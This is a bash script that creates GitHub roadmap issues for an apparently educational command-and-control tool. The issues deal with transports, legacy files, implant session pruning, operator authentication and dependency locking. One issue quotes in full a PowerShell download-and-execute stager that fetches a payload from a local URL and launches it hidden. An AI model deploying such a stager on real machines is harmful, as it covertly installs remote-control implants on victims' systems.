#!/usr/bin/env bash
# Create the c2_tool roadmap backlog: 8 issues, then optionally the project board.
#
# Run this with YOUR gh auth (the maintainer account). The Cursor app can create
# issues but cannot edit, close or delete them, so it deliberately does not run this.
#
#   gh auth status                      # confirm you are Kasperone
#   bash scripts/create-roadmap-issues.sh --dry-run
#   bash scripts/create-roadmap-issues.sh
#
# Idempotent-ish: it checks for an existing issue with the same title first, so a
# re-run after a partial failure skips what already exists.
set -euo pipefail

REPO="${REPO:-Kasperone/c2_tool}"
DRY_RUN=0
FORCE=0

for arg in "$@"; do
  case "$arg" in
    --dry-run) DRY_RUN=1 ;;
    --force) FORCE=1 ;;
    -h|--help)
      sed -n '2,12p' "$0" | sed 's/^# \{0,1\}//'
      echo "Options: --dry-run  show what would be created, write nothing"
      echo "         --force    create even if near-duplicate issues exist"
      exit 0
      ;;
    *) echo "unknown argument: $arg" >&2; exit 2 ;;
  esac
done

command -v gh >/dev/null || { echo "gh CLI not found" >&2; exit 1; }
command -v jq >/dev/null || { echo "jq not found (needed for duplicate detection)" >&2; exit 1; }
gh auth status >/dev/null 2>&1 || { echo "gh not authenticated" >&2; exit 1; }

created=0
skipped=0

# Fetch the existing titles once. The GitHub issue search API is unreliable for
# exact-title matching (a `--search "<title> in:title"` query returned nothing for
# an issue that plainly exists), so compare locally instead.
EXISTING_FILE=$(mktemp)
trap 'rm -f "$EXISTING_FILE"' EXIT
gh issue list --repo "$REPO" --state all --limit 200 --json number,title \
  > "$EXISTING_FILE" 2>/dev/null || echo "[]" > "$EXISTING_FILE"

create_issue() {
  local title="$1"
  local body="$2"

  local existing
  existing=$(jq -r --arg t "$title" '.[] | select(.title == $t) | .number' "$EXISTING_FILE" 2>/dev/null | head -1 || true)

  if [ -n "$existing" ]; then
    echo "  skip   #$existing  $title"
    skipped=$((skipped + 1))
    return 0
  fi

  if [ "$DRY_RUN" -eq 1 ]; then
    echo "  would create  $title"
    echo "       body: $(printf '%s' "$body" | wc -l) lines, $(printf '%s' "$body" | wc -c) bytes"
    created=$((created + 1))
    return 0
  fi

  local url
  url=$(gh issue create --repo "$REPO" --title "$title" --body "$body")
  echo "  created  $url"
  created=$((created + 1))
}

echo "Repo: $REPO"
[ "$DRY_RUN" -eq 1 ] && echo "DRY RUN — nothing will be written"

# Preflight: warn about open issues whose title looks like one we are about to
# create. Titles here are long, so compare on a shared prefix. This exists because
# the Cursor app can create issues but not edit or delete them, so a near-duplicate
# has to be removed by hand before running this.
dupes=$(jq -r '.[] | "\(.number)\t\(.title)"' "$EXISTING_FILE" 2>/dev/null \
  | while IFS=$'\t' read -r num title; do
      case "$title" in
        "Decide the fate of the library-only transports"*|\
        "Retire the legacy"*|\
        "Log cd results"*|"Log \`cd\` results"*|\
        "Session lifecycle"*|\
        "--ps-shellcode"*|"Operator authentication"*|\
        "Add a dependency lockfile"*|"multi_op and the real server"*)
          printf '  #%s  %s\n' "$num" "$title" ;;
      esac
    done)

if [ -n "$dupes" ]; then
  echo
  echo "WARNING — these open issues look like what this script creates:"
  echo "$dupes"
  echo
  echo "  Delete or rename them first, or they will be duplicated."
  echo "  Re-run with --force to create anyway."
  echo
  if [ "$FORCE" -ne 1 ]; then
    echo "Aborting."
    exit 3
  fi
fi

echo

# ---------------------------------------------------------------- 1. transports
create_issue \
  "Decide the fate of the library-only transports (mTLS / WebSocket / domain fronting)" \
'## Problem

Three transports exist as code or config but nothing calls them. Counting callers
outside each defining file:

| Piece | Callers |
|---|---|
| `c2/transport/mtls.py` → `create_server_ssl_context` / `create_client_ssl_context` | **0** |
| `c2/transport/websocket_client.py` → `run_websocket_client` | **0** |
| `config/default.yaml` → `domain_fronting:` block | **0 Python reads** |

The client base URL is plain `http://`, so `mtls.enabled: true` currently changes
nothing — yet `USER_GUIDE.md` §12 walks a reader through enabling it.

`mtls.py` is the largest block of code in the tree that nothing calls.

## Why it matters

For a teaching repo, half-wired code is worse than absent code: a reader cannot tell
which parts are real. `README.md` and `FEATURE_ROADMAP.md` now mark these as
*library-only*, which documents the state but does not fix it.

## Options

**A. Wire them.** Add a `transport:` key (`http` | `https-mtls` | `websocket`) read by
**both** `run_server()` and `run_client()`, and route through it:

- server: pass `create_server_ssl_context(...)` to `ThreadedHTTPServer`, or stand up a
  `websockets` server
- client: `create_client_ssl_context(...)` with an `https://` base URL, or
  `run_websocket_client(...)`
- domain fronting: connect to `real_host`, send `Host: <cdn_host>`

Real work, and needs its own tests. Cert generation shells out to `openssl`, so the
test must skip cleanly when it is absent.

**B. Delete them.** Remove `mtls.py`, `websocket_client.py`, the `mtls:` and
`domain_fronting:` YAML blocks, `USER_GUIDE.md` §12, and the `[websocket]` extra in
`pyproject.toml`.

**C. Leave as documented library code.** Keep the *library-only* marking and make each
file'"'"'s module docstring say plainly that nothing in the entry points calls it.

## Recommendation

**B**, unless there is an actual need. The value of this repo is a legible end-to-end
HTTP C2; three dead transports dilute that. If mTLS is wanted for the learning angle,
do **A** for mTLS alone and delete the other two.

## Definition of done

- Either a `transport:` switch read by both entry points with a test that exercises it,
  **or** the code and its YAML removed.
- `README.md` status table, `FEATURE_ROADMAP.md`, `AGENTS.md` and `USER_GUIDE.md` all
  agree afterwards.

## Notes

`pyproject.toml` already declares `[websocket]` and `[multiop]` extras, so wiring costs
nothing at install time. CI installs only `.[dev]`, so keep the suite passing without
either extra installed.'

# ------------------------------------------------------------- 2. legacy pair
create_issue \
  "Retire the legacy c2_server.py / c2_client.py / settings.py pair" \
'## Problem

Two parallel implementations ship in the same tree:

| Path | Status |
|---|---|
| `c2/`, `config/`, `run_server.py`, `run_client.py` | supported |
| `c2_server.py`, `c2_client.py`, `settings.py`, `encryption.py` (root) | legacy |

The legacy pair is not merely dead weight — it actively misleads:

- `settings.py` hardcodes `PORT = 80`, so a non-root learner gets `PermissionError`.
- It is a **second config source**: `c2_server.py` and `c2_client.py` each do
  `from settings import ...` for keys, paths and the encryption key, while the package
  reads `config/default.yaml`.
- `.cursorrules` used to describe only this pair, which is why a fresh agent session
  was misdirected. That file is fixed, but the code still invites the confusion.
- The root `encryption.py` builds a module-level cipher from `settings.KEY`, which the
  security rules tell contributors never to do.

## Options

**A. Archive under `legacy/`** with a `legacy/README.md` explaining it is the original
single-file version, kept for reading, unsupported and unmaintained. Preserves the
"read the idea without package structure" value.

**B. Delete** and rely on git history.

## Recommendation

**A** — the single-file version has genuine teaching value for someone meeting the
concept for the first time, and archiving keeps `git log` clean. Move `settings.py`
and the root `encryption.py` with it.

## Definition of done

- Legacy files moved or deleted; no `from settings import` remains outside `legacy/`.
- `README.md` project-structure block no longer lists the legacy files at the root
  (it currently does, lines ~254-256).
- `AGENTS.md` "Do Not" keeps the "do not add features to the legacy scripts" rule.
- A learner following `README.md` can no longer stumble onto the port-80 path.'

# ---------------------------------------------------------------- 3. log cd
create_issue \
  "Log cd results so activity_report stops under-reporting" \
'## Problem

`client/client.py` posts a successful `cd` to the **cwd endpoint** (`/title`), not the
response endpoint:

```python
ok, msg = change_directory(directory)
if ok:
    post_output(msg, "cwd_response")
```

`C2Handler.do_POST()` handles that branch by setting
`session_mgr.active_cwd = ...` and **never calls `activity_log`**. So a directory change
appears in the operator prompt but leaves no trace in the `commands` table, and
`client report` under-reports what happened on an engagement.

## Fix

Log the `cd` as a command like any other, while still updating `active_cwd`:

```python
elif self._match_path("cwd_response"):
    new_cwd = self._handle_post_data("cwd_response")
    self.session_mgr.active_cwd = new_cwd
    if self.activity_log:
        sid = self.session_mgr.active_session_id
        if not self.activity_log.attach_output(sid, new_cwd):
            self.activity_log.log_command(sid, "", output=new_cwd)
```

`attach_output()` already exists and pairs output with the oldest unanswered command
for the session (commands dequeue FIFO), so a preceding `cd /tmp` row picks this up
automatically.

Watch the ordering: `cd` produces exactly one POST, and the command row was written on
dequeue, so the pairing is 1:1 — no change to the wire format.

## Definition of done

- A `cd` shows up in the `commands` table with its result.
- `client report commands` includes it.
- A test in `tests/test_activity_log.py` (or `test_handler.py`) covers the pairing.
- `FEATURE_ROADMAP.md` known-defects list drops this entry.'

# --------------------------------------------------- 4. session lifecycle
create_issue \
  "Session lifecycle: prune dead implants, optional auto-switch to newest" \
'## Problem

Session ids are `user@host@epoch`, so **every client restart creates a new session** and
the old one stays in the table forever. Observed during local testing: three client
restarts left three sessions, with the first two permanently dead.

Current mitigation is informational only — `sessions` shows `(last beacon Ns ago)` and
queueing a command for a quiet session prints a warning after 120 s. But:

- there is no way to remove a dead session (`kill`/prune does not exist in the console),
- the dead session stays `active_session_id`, so commands keep going nowhere until the
  operator notices and runs `use <new id>`,
- nothing in `sessions` distinguishes "restarted" from "rebooting".

## Proposed

**Console commands**
- `kill <id>` — drop a session and its queue (does not signal the implant)
- `prune` — drop every session whose last beacon is older than N seconds, printing what
  it removed

**Optional auto-switch**
- when a *new* session registers and the active session has been quiet for longer than
  the beacon interval, switch to the new one and say so

Auto-switch should be opt-in (`server.auto_switch_on_new_session: false` by default) so
an operator running several implants is not yanked around.

## Definition of done

- `kill <id>` and `prune` work, with tests in `tests/test_sessions.py`.
- Auto-switch is configurable and defaults off.
- `AGENTS.md` console command list and `USER_GUIDE.md` server-commands table updated.
- `FEATURE_ROADMAP.md` known-defects list drops this entry.'

# -------------------------------------------------------- 5. rename the flag
create_issue \
  "--ps-shellcode emits a download stager, not shellcode — rename it" \
'## Problem

The flag is misleading. `generate_payload.py --ps-shellcode` emits:

```powershell
$url = "http://localhost:8080/payload"
$output = "$env:TEMP\c2_client.exe"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Invoke-WebRequest -Uri $url -OutFile $output
Start-Process -FilePath $output -WindowStyle Hidden
```

That is a download-and-execute stager. There is no shellcode, no in-memory loading, no
position-independent code.

Anyone reading `README.md` or `FEATURE_ROADMAP.md` before this week'"'"'s audit would have
believed real shellcode generation shipped.

## Fix

**Rename the flag** to `--ps-stager` (keep `--ps-shellcode` as a deprecated alias so
existing scripts do not break), rename `generate_ps_shellcode()` to
`generate_ps_stager()`, and update:

- `generate_payload.py` argument help
- `README.md` payload section
- `USER_GUIDE.md` §7 argument table
- `FEATURE_ROADMAP.md` Phase 1 note

## Definition of done

- New flag works, old flag still works with a deprecation note on stderr.
- No doc claims shellcode generation.
- A test that the generated `.ps1` contains `Invoke-WebRequest` and that the alias
  parses.'

# ------------------------------------------------------------ 6. operator auth
create_issue \
  "Operator authentication on the real team server" \
'## Problem

`run_server.py` has no authentication. Anyone who can reach the port can queue commands
by speaking the wire protocol, and the operator console is whatever stdin is attached.

`c2/modules/multi_op.py` does have `OperatorAuth` (SQLite, token-based), but it backs a
**separate aiohttp server** that shares no `SessionManager` with the real one — so none
of that protection reaches `run_server.py`.

## Proposed

Reuse the `multi_op` design rather than inventing another:

- `operators.db` with hashed tokens (reuse `OperatorAuth`)
- a `--token` / `C2_OPERATOR_TOKEN` for the console, or a login prompt at startup
- **decide explicitly whether the implant channel is authenticated too.** It currently
  is not: a valid `encryption.key` is the only credential. Document whichever answer
  you pick — "the key is the auth" is a legitimate choice for a teaching tool, but it
  must be stated.

## Warning

This touches the wire protocol if the implant channel is authenticated. Do **not** land
that half-done; either leave the implant channel as-is and authenticate only the
console, or do both sides in one PR with tests.

## Definition of done

- Console access requires a credential.
- `README.md`, `AGENTS.md` and `USER_GUIDE.md` state plainly what is and is not
  authenticated.
- Tests cover the auth check.'

# --------------------------------------------------------------- 7. lockfile
create_issue \
  "Add a dependency lockfile" \
'## Problem

`pyproject.toml` uses lower bounds (`cryptography>=41.0.0`, `requests>=2.28.0`, …) and
there is no lockfile. Deliberate for a teaching repo, but it means two learners
installing six months apart can get different transitive trees, which makes bug reports
hard to reproduce.

## Proposed

Pick one:

- `pip-tools` → `requirements.lock.txt` from `pyproject.toml`
- `uv` → `uv.lock`
- keep lower bounds but pin only the **core four** in `requirements.txt` (which
  currently lists 7 bare names with no versions)

Add a CI job that installs from the lockfile so drift is caught.

## Definition of done

- A lockfile exists and CI installs from it.
- `CONTRIBUTING.md` says which file to edit and which to regenerate.
- `requirements.txt` either pins versions or is documented as the "loose" path.'

# ------------------------------------------------------------ 8. multi_op split
create_issue \
  "multi_op and the real server share no state" \
'## Problem

`c2/modules/multi_op.py` runs `AsyncC2Server` (aiohttp) with its own `OperatorAuth` and
its own session handling. It is reachable from the implant (`client multiop server
start`) but has **no relationship** to `c2/server/server.py` or `SessionManager`.

So "multi-operator support" as described in `FEATURE_ROADMAP.md` means two unrelated
servers, not two operators on one server. The roadmap now marks this **partial**, but
the code still implies otherwise.

## Options

**A. Make it the real multi-operator path.** Extract `SessionManager` behind an
interface both servers use, so operators on the aiohttp server see the same sessions.
This is a substantial refactor and conflicts with the "no async in the core" rule —
needs a deliberate decision about whether the core goes async.

**B. Demote it.** Treat `multi_op` as a standalone lab module: fix its docstring and
module help to say it is a separate server with separate sessions, and drop the
"multi-operator" framing from the docs until someone builds the shared-state version.

## Recommendation

**B** for now. **A** is a rewrite, not a feature — it belongs in its own design
discussion, and the roadmap already lists "compiled implant / async core" as out of
scope.

## Definition of done

- Either shared session state across both servers, **or** docs and module help describe
  `multi_op` honestly as standalone.'

echo
echo "Done: $created created, $skipped skipped."

cat <<'NEXT'

Next: create the project board (needs your account — the Cursor app has no
project permission).

  1. https://github.com/users/Kasperone/projects/new  →  "c2_tool roadmap"
  2. Link the repository when prompted.
  3. Rename the default Status options to, in order:
       Backlog / Ready / In progress / In review / Done
  4. Optional fields:  Priority (P1,P2,P3)   Area (core,transports,docs,post-ex)
  5. Add the 8 issues. Suggested columns:
       Ready     — transports, legacy pair, rename --ps-shellcode
       Backlog   — cd logging, session lifecycle, operator auth,
                   lockfile, multi_op state
  6. Enable the built-in workflows: item closed → Done; PR merged → Done.

Then delete the two probe issues left by the agent:
  gh issue close 33 34 --reason "not planned"   # or delete them in the UI
NEXT
